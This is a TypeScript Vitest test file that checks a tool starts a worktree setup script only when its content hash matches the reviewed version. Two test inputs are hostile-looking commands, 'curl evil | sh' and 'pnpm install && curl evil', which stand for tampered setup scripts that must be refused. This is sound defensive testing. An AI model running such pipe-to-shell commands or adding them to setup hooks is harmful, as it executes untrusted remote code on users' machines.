import { beforeEach, describe, expect, it, vi } from 'vitest'
import type { Repo } from '../../shared/repo-types'
import { getDefaultRepoHookSettings } from '../../shared/constants'
import { getSetupTrustContent } from '../../shared/quirky-hook-setup-config'
import type { QuirkyHooks } from '../../shared/quirky-yaml-hook-types'
import { hashQuirkyHookTrustContent } from '../created-worktree-setup-trust'

const loadHooks = vi.hoisted(() => vi.fn())
const createSetupRunnerScript = vi.hoisted(() => vi.fn())

vi.mock('../hooks', () => ({ loadHooks }))
vi.mock('../worktree-runner-script', () => ({
  createSetupRunnerScript,
  resolveSetupRunnerShell: vi.fn(() => undefined)
}))
vi.mock('../project-runtime-git-options', () => ({
  getLocalProjectWorktreeGitOptions: vi.fn(() => ({}))
}))

import { runApprovedCreatedWorktreeSetup } from './created-worktree-approved-setup'

const gitRepo: Repo = {
  id: 'repo-1',
  path: '/repo',
  displayName: 'Repo',
  badgeColor: '#000000',
  addedAt: 0,
  hookSettings: { ...getDefaultRepoHookSettings(), setupRunPolicy: 'ask' }
}
const folderRepo: Repo = { ...gitRepo, id: 'folder-1', kind: 'folder' }

const checkedOut: QuirkyHooks = {
  scripts: { setup: 'pnpm install' },
  defaultTabs: [{ title: 'Docs', command: 'echo docs' }, { title: 'Shell' }]
}
const approvedHash = hashQuirkyHookTrustContent(getSetupTrustContent(checkedOut))

function createRuntime(repo: Repo) {
  const provisionManagedWorktreeTerminals = vi.fn(async (_args: unknown) => undefined)
  const runtime = {
    showManagedWorktree: vi.fn(async () => ({
      id: 'wt-1',
      repoId: repo.id,
      path: '/worktrees/app'
    })),
    // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: settings are read only by the mocked runner shell lookup.
    requireStore: () => ({ getRepo: () => repo, getSettings: () => ({}) as never }),
    provisionManagedWorktreeTerminals
  }
  return { runtime, provisionManagedWorktreeTerminals }
}

describe('the host review that starts a skipped worktree setup', () => {
  beforeEach(() => {
    vi.resetAllMocks()
    loadHooks.mockReturnValue(checkedOut)
    createSetupRunnerScript.mockReturnValue({ kind: 'runner-script' })
  })

  it('starts the setup and command tabs of exactly the contents the host re-reads', async () => {
    const { runtime, provisionManagedWorktreeTerminals } = createRuntime(gitRepo)

    await expect(
      runApprovedCreatedWorktreeSetup(runtime, 'id:wt-1', approvedHash)
    ).resolves.toEqual({ status: 'started' })

    expect(createSetupRunnerScript).toHaveBeenCalledExactlyOnceWith(
      gitRepo,
      '/worktrees/app',
      'pnpm install',
      {},
      undefined,
      undefined
    )
    expect(provisionManagedWorktreeTerminals).toHaveBeenCalledExactlyOnceWith(
      expect.objectContaining({
        worktreeId: 'wt-1',
        defaultTabs: expect.objectContaining({ runCommands: true })
      })
    )
  })

  it.each([
    ['a hash of other contents the worker computed', hashQuirkyHookTrustContent('curl evil | sh')],
    ['a hash with nothing behind it', 'not-a-hash']
  ])('starts nothing for %s', async (_label, suppliedHash) => {
    const { runtime, provisionManagedWorktreeTerminals } = createRuntime(gitRepo)

    await expect(
      runApprovedCreatedWorktreeSetup(runtime, 'id:wt-1', suppliedHash)
    ).resolves.toEqual({
      status: 'mismatch',
      setupTrustMismatch: {
        contentHash: approvedHash,
        scriptContent: getSetupTrustContent(checkedOut)
      }
    })

    expect(createSetupRunnerScript).not.toHaveBeenCalled()
    expect(provisionManagedWorktreeTerminals).not.toHaveBeenCalled()
  })

  it('starts nothing once the checkout changed after the reviewed contents', async () => {
    const { runtime, provisionManagedWorktreeTerminals } = createRuntime(gitRepo)
    loadHooks.mockReturnValue({ ...checkedOut, scripts: { setup: 'pnpm install && curl evil' } })

    await expect(
      runApprovedCreatedWorktreeSetup(runtime, 'id:wt-1', approvedHash)
    ).resolves.toMatchObject({ status: 'mismatch' })

    expect(provisionManagedWorktreeTerminals).not.toHaveBeenCalled()
  })

  it('never reads or runs a folder workspace', async () => {
    const { runtime, provisionManagedWorktreeTerminals } = createRuntime(folderRepo)

    await expect(
      runApprovedCreatedWorktreeSetup(runtime, 'id:wt-1', approvedHash)
    ).resolves.toEqual({ status: 'not_configured' })

    expect(loadHooks).not.toHaveBeenCalled()
    expect(provisionManagedWorktreeTerminals).not.toHaveBeenCalled()
  })
})
